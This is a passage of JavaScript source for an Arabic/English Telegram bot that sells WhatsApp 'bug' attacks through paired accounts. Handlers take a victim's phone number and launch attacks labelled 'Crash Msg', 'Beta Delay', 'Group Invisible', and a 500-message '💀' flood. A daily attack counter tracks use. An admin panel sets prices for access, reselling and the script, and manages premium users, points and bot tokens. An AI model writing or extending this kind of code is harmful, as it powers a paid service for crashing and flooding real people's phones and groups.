                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Crash Msg on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (crashmsgLogic && crashmsgLogic.crashmsg) { await crashmsgLogic.crashmsg(client, targetJid); }
                        const doneMsg = lang === 'en' ? `✅ <b>Targeted</b> ${targetNum}\n📱 Crash Msg` : `✅ <b>تم استهداف</b> ${targetNum}\n📱 كراش رسالة`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                case 'enter_sayrepeat_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Say Repeat on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (sayRepeatLogic && sayRepeatLogic.sayRepeat) { await sayRepeatLogic.sayRepeat(client, targetJid, '💀', 500); }
                        const doneMsg = lang === 'en' ? `✅ <b>Targeted</b> ${targetNum}\n📱 Say Repeat` : `✅ <b>تم استهداف</b> ${targetNum}\n📱 تكرار رسالة`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                case 'enter_betadelay_target': {
                    const targetNum = ctx.message.text;
                    clearState(userId);
                    if (!targetNum) { await ctx.reply('❌'); return; }
                    const targetJid = `${targetNum.replace(/[^0-9]/g, '')}@s.whatsapp.net`;
                    const session = GetSessionForUser(userId, chatId);
                    if (session.error) { await ctx.reply(session.error); return; }
                    const client = session.sock;
                    try {
                        const [exists] = await client.onWhatsApp(targetJid);
                        if (!exists) { await ctx.reply(lang === 'en' ? '❌ Not on WhatsApp' : '❌ ليس على واتساب'); return; }
                        log('command', ctx.from.first_name, `Beta Delay on ${targetNum}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetNum.replace(/[^0-9]/g,''), lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (BetaDelayLogic && BetaDelayLogic.BetaDelay) { await BetaDelayLogic.BetaDelay(client, targetJid); }
                        const doneMsg = lang === 'en' ? `✅ <b>Targeted</b> ${targetNum}\n📱 Beta Delay` : `✅ <b>تم استهداف</b> ${targetNum}\n📱 بيتا ديلاي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

                case 'enter_groupinvis_target': {
                    const targetJid = ctx.message.text;
                    clearState(userId);
                    if (!targetJid) { await ctx.reply('❌'); return; }
                    if (!waSessions[chatId] || waSessions[chatId].length === 0) {
                        await ctx.reply(lang === 'en' ? '❌ You must pair your personal number first.' : '❌ لازم تربط رقمك الشخصي الأول.');
                        return;
                    }
                    const session = waSessions[chatId][Math.floor(Math.random() * waSessions[chatId].length)];
                    const client = session.sock;
                    try {
                        log('command', ctx.from.first_name, `Group Invisible on ${targetJid}`);
                        incrementDailyAttack(userId);
                        const notifMsg = await replyWithPhotoRaw(ctx, LoveLogo, { caption: BvgNORLove(targetJid, lang) + `\n\n👨‍💻 ${DEVELOPER.full}`, parse_mode: 'HTML' });
                        if (groupInInvisLogic && groupInInvisLogic.groupInInvis) { await groupInInvisLogic.groupInInvis(client, targetJid); }
                        const doneMsg = lang === 'en' ? `✅ <b>Finished group targeting</b> ${targetJid}\n📱 Group Invisible` : `✅ <b>تم استهداف الجروب</b> ${targetJid}\n📱 جروب مخفي`;
                        try { await ctx.api.raw.editMessageCaption({ chat_id: chatId, message_id: notifMsg.message_id, caption: doneMsg, parse_mode: 'HTML' }); }
                        catch { await ctx.reply(doneMsg, { parse_mode: 'HTML' }); }
                    } catch (err) { await ctx.reply(`❌ ${err.message}`, { parse_mode: 'HTML' }); }
                    break;
                }

case 'enter_reqpair': {
                    const number = ctx.message.text;
                    clearState(userId);
                    if (!number) { await ctx.reply('❌'); return; }
                    const cleanNumber = number.replace(/[^0-9]/g, '');
                    const msg = lang === 'en'
                        ? `<blockquote>⏳ Connecting to WhatsApp...\n📱 Number: ${cleanNumber}\n\nPlease wait for the pairing code.</blockquote>`
                        : `<blockquote>⏳ جاري الاتصال بواتساب...\n📱 الرقم: ${cleanNumber}\n\nالرجاء الانتظار للحصول على كود الربط.</blockquote>`;
                    await ctx.reply(msg, { parse_mode: 'HTML' });
                    await StartLovingNOR(chatId, cleanNumber, NOR);
                    break;
                }
                
                case 'admin_broadcast': {
                    if (!isAdmin(userId)) { clearState(userId); return; }
                    const userFile = path.join(LoveDir, 'user.json');
                    if (!fs.existsSync(userFile)) { await ctx.reply('❌ No users'); clearState(userId); return; }
                    const users = JSON.parse(fs.readFileSync(userFile));
                    const statusMsg = await ctx.reply(
                        lang === 'en' ? `📣 Broadcasting to ${users.length} users...` : `📣 بدء الإذاعة لـ ${users.length} مستخدم...`,
                        { parse_mode: 'HTML' }
                    );
                    let success = 0, failed = 0;
                    const broadcastText = ctx.message.text || '';
                    const replyMsg = ctx.message.reply_to_message;
                    for (const user of users) {
                        try {
                            if (replyMsg) {
                                await ctx.api.copyMessage(user.id, chatId, replyMsg.message_id);
                            } else if (broadcastText) {
                                await ctx.api.sendMessage(user.id, broadcastText, { parse_mode: 'HTML' });
                            }
                            success++;
                        } catch { failed++; }
                        await new Promise(resolve => setTimeout(resolve, 50));
                    }
                    clearState(userId);
                    const finalMsg = lang === 'en'
                        ? `<blockquote>✅ <b>Broadcast Completed</b>\n\n👥 Total: ${users.length}\n📨 Success: ${success}\n🚫 Failed: ${failed}</blockquote>`
                        : `<blockquote>✅ <b>تم الانتهاء من الإذاعة</b>\n\n👥 الإجمالي: ${users.length}\n📨 نجاح: ${success}\n🚫 فشل: ${failed}</blockquote>`;
                    try { await ctx.api.raw.editMessageText({ chat_id: chatId, message_id: statusMsg.message_id, text: finalMsg, parse_mode: 'HTML' }); }
                    catch { await ctx.reply(finalMsg, { parse_mode: 'HTML' }); }
                    break;
                }
                
                case 'admin_add_admin': {
                    const newAdminId = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    if (!db2.admins) db2.admins = [];
                    if (!db2.admins.includes(newAdminId)) {
                        db2.admins.push(newAdminId);
                        saveDB(db2);
                        await ctx.reply(`<blockquote>✅ Added admin: <code>${newAdminId}</code></blockquote>`, { parse_mode: 'HTML' });
                    } else {
                        await ctx.reply(`<blockquote>⚠️ Already an admin.</blockquote>`, { parse_mode: 'HTML' });
                    }
                    break;
                }
                
                case 'admin_remove_admin': {
                    const removeId = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    db2.admins = (db2.admins || []).filter(id => id !== removeId);
                    saveDB(db2);
                    await ctx.reply(`<blockquote>✅ Removed admin: <code>${removeId}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_add_force_sub': {
                    const channel = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    if (!db2.forceSub) db2.forceSub = [];
                    if (!db2.forceSub.includes(channel)) {
                        db2.forceSub.push(channel);
                        saveDB(db2);
                        await ctx.reply(`<blockquote>✅ Added force sub channel: <code>${channel}</code></blockquote>`, { parse_mode: 'HTML' });
                    } else {
                        await ctx.reply(`<blockquote>⚠️ Already exists.</blockquote>`, { parse_mode: 'HTML' });
                    }
                    break;
                }
                
                case 'admin_remove_force_sub': {
                    const channel = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    db2.forceSub = (db2.forceSub || []).filter(c => c !== channel);
                    saveDB(db2);
                    await ctx.reply(`<blockquote>✅ Removed channel: <code>${channel}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_add_premium': {
                    const id = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    if (!db2.premium.includes(id)) { db2.premium.push(id); saveDB(db2); }
                    await ctx.reply(`<blockquote>✅ Added premium: <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_remove_premium': {
                    const id = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    db2.premium = db2.premium.filter(p => p !== id);
                    saveDB(db2);
                    await ctx.reply(`<blockquote>✅ Removed premium: <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_add_reseller': {
                    const id = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    if (!db2.resellers.includes(id)) { db2.resellers.push(id); saveDB(db2); }
                    await ctx.reply(`<blockquote>✅ Added reseller: <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_remove_reseller': {
                    const id = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    db2.resellers = db2.resellers.filter(r => r !== id);
                    saveDB(db2);
                    await ctx.reply(`<blockquote>✅ Removed reseller: <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }

                case 'admin_set_daily_limit': {
                    const newLimit = parseInt(ctx.message.text.trim());
                    clearState(userId);
                    if (isNaN(newLimit) || newLimit < 0) {
                        await ctx.reply(lang === 'en' ? '❌ Invalid number.' : '❌ رقم غير صالح.');
                        return;
                    }
                    let db2 = getDB();
                    db2.dailyAttackLimit = newLimit;
                    saveDB(db2);
                    await ctx.reply(lang === 'en'
                        ? `<blockquote>✅ Daily attack limit set to <b>${newLimit}</b></blockquote>`
                        : `<blockquote>✅ تم تحديد حد الهجمات اليومي إلى <b>${newLimit}</b></blockquote>`,
                        { parse_mode: 'HTML' });
                    break;
                }

                case 'admin_set_invite_reward': {
                    const newReward = parseInt(ctx.message.text.trim());
                    clearState(userId);
                    if (isNaN(newReward) || newReward < 0) {
                        await ctx.reply(lang === 'en' ? '❌ Invalid number.' : '❌ رقم غير صالح.');
                        return;
                    }
                    let db2 = getDB();
                    db2.inviteReward = newReward;
                    saveDB(db2);
                    await ctx.reply(lang === 'en'
                        ? `<blockquote>✅ Invite reward set to <b>${newReward}</b> points</blockquote>`
                        : `<blockquote>✅ تم تحديد مكافأة الدعوة إلى <b>${newReward}</b> نقطة</blockquote>`,
                        { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_add_token': {
                    const newToken = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    if (!db2.tokens) db2.tokens = [];
                    if (!db2.tokens.find(t => t.token === newToken)) {
                        db2.tokens.push({ token: newToken, owner: userId.toString() });
                        saveDB(db2);
                        startNORLoveBot(newToken);
                        await ctx.reply(`<blockquote>✅ Token added and bot started.</blockquote>`, { parse_mode: 'HTML' });
                    } else {
                        await ctx.reply(`<blockquote>⚠️ Token already exists.</blockquote>`, { parse_mode: 'HTML' });
                    }
                    break;
                }
                
                case 'admin_remove_token': {
                    const removeToken = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    db2.tokens = db2.tokens.filter(t => t.token !== removeToken);
                    saveDB(db2);
                    if (activeBots[removeToken]) { try { await activeBots[removeToken].stop(); } catch {} delete activeBots[removeToken]; }
                    await ctx.reply(`<blockquote>✅ Token removed.</blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_ban_user': {
                    const id = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    if (!db2.banned) db2.banned = [];
                    if (!db2.banned.includes(id)) { db2.banned.push(id); saveDB(db2); }
                    await ctx.reply(`<blockquote>🚫 Banned: <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_unban_user': {
                    const id = ctx.message.text.trim();
                    clearState(userId);
                    let db2 = getDB();
                    db2.banned = (db2.banned || []).filter(b => b !== id);
                    saveDB(db2);
                    await ctx.reply(`<blockquote>✅ Unbanned: <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'points_add_user': {
                    const id = ctx.message.text.trim();
                    state.data.targetUser = id;
                    state.action = 'points_add_amount';
                    await ctx.reply(`<blockquote>💰 Send the amount of points to add to <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'points_add_amount': {
                    const amount = parseInt(ctx.message.text);
                    clearState(userId);
                    if (isNaN(amount)) { await ctx.reply('❌ Invalid number'); return; }
                    addUserPoints(state.data.targetUser, amount);
                    const newBal = getUserPoints(state.data.targetUser);
                    await ctx.reply(`<blockquote>✅ Added ${amount} points to <code>${state.data.targetUser}</code>\nNew balance: ${newBal}</blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'points_remove_user': {
                    const id = ctx.message.text.trim();
                    state.data.targetUser = id;
                    state.action = 'points_remove_amount';
                    await ctx.reply(`<blockquote>💰 Send the amount of points to remove from <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'points_remove_amount': {
                    const amount = parseInt(ctx.message.text);
                    clearState(userId);
                    if (isNaN(amount)) { await ctx.reply('❌ Invalid number'); return; }
                    addUserPoints(state.data.targetUser, -amount);
                    const newBal = getUserPoints(state.data.targetUser);
                    await ctx.reply(`<blockquote>✅ Removed ${amount} points from <code>${state.data.targetUser}</code>\nNew balance: ${newBal}</blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'points_set_user': {
                    const id = ctx.message.text.trim();
                    state.data.targetUser = id;
                    state.action = 'points_set_amount';
                    await ctx.reply(`<blockquote>💰 Send the new points value for <code>${id}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'points_set_amount': {
                    const amount = parseInt(ctx.message.text);
                    clearState(userId);
                    if (isNaN(amount)) { await ctx.reply('❌ Invalid number'); return; }
                    setUserPoints(state.data.targetUser, amount);
                    await ctx.reply(`<blockquote>✅ Points set to ${amount} for <code>${state.data.targetUser}</code></blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'points_view_user': {
                    const id = ctx.message.text.trim();
                    clearState(userId);
                    const pts = getUserPoints(id);
                    await ctx.reply(`<blockquote>🔍 User <code>${id}</code> has ${pts === Infinity ? '∞' : pts} points.</blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'admin_set_welcome': {
                    const msg = ctx.message.text || '';
                    clearState(userId);
                    let db2 = getDB();
                    db2.welcomeMsg = msg;
                    saveDB(db2);
                    await ctx.reply(`<blockquote>✅ Welcome message updated.</blockquote>`, { parse_mode: 'HTML' });
                    break;
                }
                
                case 'set_price_access':
                case 'set_price_resell':
                case 'set_price_script': {
                    const price = ctx.message.text.trim();
                    let pdb = getDB();
                    if (state.action === 'set_price_access') pdb.prices_access = price;
                    else if (state.action === 'set_price_resell') pdb.prices_resell = price;
                    else if (state.action === 'set_price_script') pdb.prices_script = price;
                    saveDB(pdb);
                    clearState(userId);
                    const pkb = createBackKeyboard('admin_panel', lang);
                    await ctx.reply(`<blockquote>✅ ${lang === 'en' ? 'Price updated' : 'تم تحديث السعر'}: ${price}</blockquote>`, { reply_markup: pkb, parse_mode: 'HTML' });
                    break;
                }
            }
        });

        
        NOR.callbackQuery('admin_panel', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) {
                const keyboard = createBackKeyboard('back_main', lang);
                const msg = lang === 'en' ? `<blockquote>⛔ Not authorized.</blockquote>` : `<blockquote>⛔ غير مصرح لك.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: keyboard });
                return;
            }
            const keyboard = createAdminKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>⚙️ <b>Admin Panel</b>\n\nSelect an option below to manage the bot.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>⚙️ <b>لوحة تحكم الأدمن</b>\n\nاختر خيار من الأزرار بالأسفل لإدارة البوت.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('admin_broadcast', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            setState(userId, 'admin_broadcast');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>📢 <b>Broadcast</b>\n\nSend the message you want to broadcast to all users.\nYou can also reply to a photo/video with any text to broadcast media.</blockquote>`
                : `<blockquote>📢 <b>برودكاست</b>\n\nأرسل الرسالة التي تريد بثها لكل المستخدمين.\nيمكنك أيضاً الرد على صورة/فيديو بأي نص لبث الوسائط.</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        
        NOR.callbackQuery('admin_prices', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = { inline_keyboard: [
                [
                    { text: lang === 'en' ? 'Access' : 'وصول', callback_data: 'set_price_access', style: 'success', icon_custom_emoji_id: '5197269100878907942' },
                    { text: lang === 'en' ? 'Resell' : 'ري سيلل', callback_data: 'set_price_resell', style: 'primary', icon_custom_emoji_id: '5197269100878907942' }
                ],
                [
                    { text: lang === 'en' ? 'Script' : 'سكربت', callback_data: 'set_price_script', style: 'success', icon_custom_emoji_id: '5197269100878907942' },
                    { text: '🔙', callback_data: 'admin_panel', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};
            const prices = {
                access: db.prices_access || '15$',
                resell: db.prices_resell || '30$',
                script: db.prices_script || '100$'
            };
            const msg = lang === 'en'
                ? `<blockquote>💰 <b>Current Prices</b>\n\n✅ Access: <b>${prices.access}</b>\n✅ Resell: <b>${prices.resell}</b>\n✅ Script: <b>${prices.script}</b>\n\nClick a button to change.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>💰 <b>الأسعار الحالية</b>\n\n✅ وصول دائم: <b>${prices.access}</b>\n✅ ري سيلل دائم: <b>${prices.resell}</b>\n✅ السكربت: <b>${prices.script}</b>\n\nاضغط على زر لتغيير السعر.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('set_price_access', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'set_price_access');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send new price for Access:</blockquote>` : `<blockquote>أرسل السعر الجديد للوصول:</blockquote>`,
                { reply_markup: kb }
            );
        });
        NOR.callbackQuery('set_price_resell', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'set_price_resell');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send new price for Resell:</blockquote>` : `<blockquote>أرسل السعر الجديد للري سيلل:</blockquote>`,
                { reply_markup: kb }
            );
        });
        NOR.callbackQuery('set_price_script', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'set_price_script');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send new price for Script:</blockquote>` : `<blockquote>أرسل السعر الجديد للسكربت:</blockquote>`,
                { reply_markup: kb }
            );
        });

        
        NOR.callbackQuery('admin_stats', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createBackKeyboard('admin_panel', lang);
            const userFile = path.join(LoveDir, 'user.json');
            let totalUsers = 0;
            if (fs.existsSync(userFile)) totalUsers = JSON.parse(fs.readFileSync(userFile)).length;
            const totalPremium = (db.premium || []).length;
            const totalResellers = (db.resellers || []).length;
            const totalTokens = (db.tokens || []).length;
            const totalAdmins = (db.admins || []).length;
            const totalBanned = (db.banned || []).length;
            const totalForceSub = (db.forceSub || []).length;
            const totalSessions = Object.values(waSessions).reduce((sum, arr) => sum + (Array.isArray(arr) ? arr.length : 0), 0);
            const todayKey = getTodayKey();
            const todayAttacks = (db.dailyAttacks && db.dailyAttacks[todayKey]) ? Object.keys(db.dailyAttacks[todayKey]).length : 0;
            const totalTodayAttacks = (db.dailyAttacks && db.dailyAttacks[todayKey]) ? Object.values(db.dailyAttacks[todayKey]).reduce((a, b) => a + b, 0) : 0;
            const dailyLimit = db.dailyAttackLimit !== undefined ? db.dailyAttackLimit : 3;
            const inviteReward = db.inviteReward !== undefined ? db.inviteReward : 10;
            const uptime = getRuntime();
            const msg = lang === 'en'
                ? `<blockquote>${CE.chart} <b>Statistics</b>\n\n👥 Users: ${totalUsers}\n⭐ Premium: ${totalPremium}\n🔄 Resellers: ${totalResellers}\n⚙️ Admins: ${totalAdmins}\n🚫 Banned: ${totalBanned}\n🤖 Bots: ${totalTokens}\n📱 WA Sessions: ${totalSessions}\n📢 Force Sub: ${totalForceSub}\n⏱️ Uptime: ${uptime}\n` +
                `🔥 Daily Limit: ${dailyLimit}\n` +
                `🎁 Invite Reward: ${inviteReward}\n` +
                `📊 Today Attackers: ${todayAttacks}\n` +
                `📊 Today Attacks: ${totalTodayAttacks}</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.chart} <b>الإحصائيات</b>\n\n👥 المستخدمين: ${totalUsers}\n⭐ المميزين: ${totalPremium}\n🔄 التجار: ${totalResellers}\n⚙️ الأدمنية: ${totalAdmins}\n🚫 المحظورين: ${totalBanned}\n🤖 البوتات: ${totalTokens}\n📱 جلسات واتساب: ${totalSessions}\n📢 اشتراك إجباري: ${totalForceSub}\n⏱️ مدة التشغيل: ${uptime}\n` +
                `🔥 الحد اليومي: ${dailyLimit}\n` +
                `🎁 مكافأة الدعوة: ${inviteReward}\n` +
                `📊 مهاجمين اليوم: ${todayAttacks}\n` +
                `📊 هجمات اليوم: ${totalTodayAttacks}</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('admin_admins', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createSubAdminKeyboard('admin', lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.people} <b>Manage Admins</b>\n\n➕ Add Admin — Send user ID\n➖ Remove Admin — Send user ID\n📋 List — View all admins</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.people} <b>إدارة الأدمنية</b>\n\n➕ إضافة أدمن — أرسل ID المستخدم\n➖ إزالة أدمن — أرسل ID المستخدم\n📋 القائمة — عرض كل الأدمنية</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('add_admin', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_add_admin');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send the user ID to add as admin:</blockquote>` : `<blockquote>أرسل ID المستخدم لإضافته أدمن:</blockquote>`,
                { reply_markup: kb }
            );
        });
        NOR.callbackQuery('remove_admin', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_remove_admin');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send the admin ID to remove:</blockquote>` : `<blockquote>أرسل ID الأدمن لإزالته:</blockquote>`,
                { reply_markup: kb }
            );
        });
        NOR.callbackQuery('list_admin', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createBackKeyboard('admin_panel', lang);
            const admins = [config.adminId.toString(), ...(db.admins || [])];
            const msg = `<blockquote>📋 <b>${lang === 'en' ? 'Admin List' : 'قائمة الأدمنية'}</b>\n\n${admins.map((id, i) => `${i + 1}. <code>${id}</code>${id === config.adminId.toString() ? ' 👑' : ''}`).join('\n')}</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('admin_force_sub', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createSubAdminKeyboard('force_sub', lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.satellite} <b>Force Subscription</b>\n\n➕ Add Channel — Send @username\n➖ Remove Channel — Send @username\n📋 List — View channels</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>📢 <b>الاشتراك الإجباري</b>\n\n➕ إضافة قناة — أرسل @username\n➖ إزالة قناة — أرسل @username\n📋 القائمة — عرض القنوات</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('add_force_sub', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_add_force_sub');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send channel @username to add:</blockquote>` : `<blockquote>أرسل @username للقناة لإضافتها:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('remove_force_sub', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'admin_remove_force_sub');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
                lang === 'en' ? `<blockquote>Send channel @username to remove:</blockquote>` : `<blockquote>أرسل @username للقناة لإزالتها:</blockquote>`,
{ reply_markup: kb }
);
        });
        NOR.callbackQuery('list_force_sub', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createBackKeyboard('admin_panel', lang);
            const channels = db.forceSub || [];
            const msg = channels.length > 0
                ? `<blockquote>📋 <b>${lang === 'en' ? 'Force Sub Channels' : 'قنوات الاشتراك الإجباري'}</b>\n\n${channels.map((c, i) => `${i + 1}. ${c}`).join('\n')}</blockquote>`
                : `<blockquote>📋 ${lang === 'en' ? 'No channels set.' : 'لا توجد قنوات.'}</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('admin_points', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            if (!isAdmin(userId)) return;
            const keyboard = createPointsKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.diamond} <b>Manage User Points</b>\n\n➕ Add Points — Add points to a user\n➖ Remove Points — Deduct points\n🔧 Set Points — Set exact value\n🔍 View Points — Check a user's balance</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>💎 <b>إدارة نقاط المستخدمين</b>\n\n➕ إضافة نقاط — أضف نقاط لمستخدم\n➖ خصم نقاط — خصم نقاط من مستخدم\n🔧 تعيين نقاط — ضبط قيمة محددة\n🔍 عرض نقاط — شوف رصيد مستخدم</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        NOR.callbackQuery('points_add', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const lang = getDB().lang[userId] || 'ar';
            setState(userId, 'points_add_user');
            const kb = createCancelKeyboard(lang);
            await editOrReply(ctx,
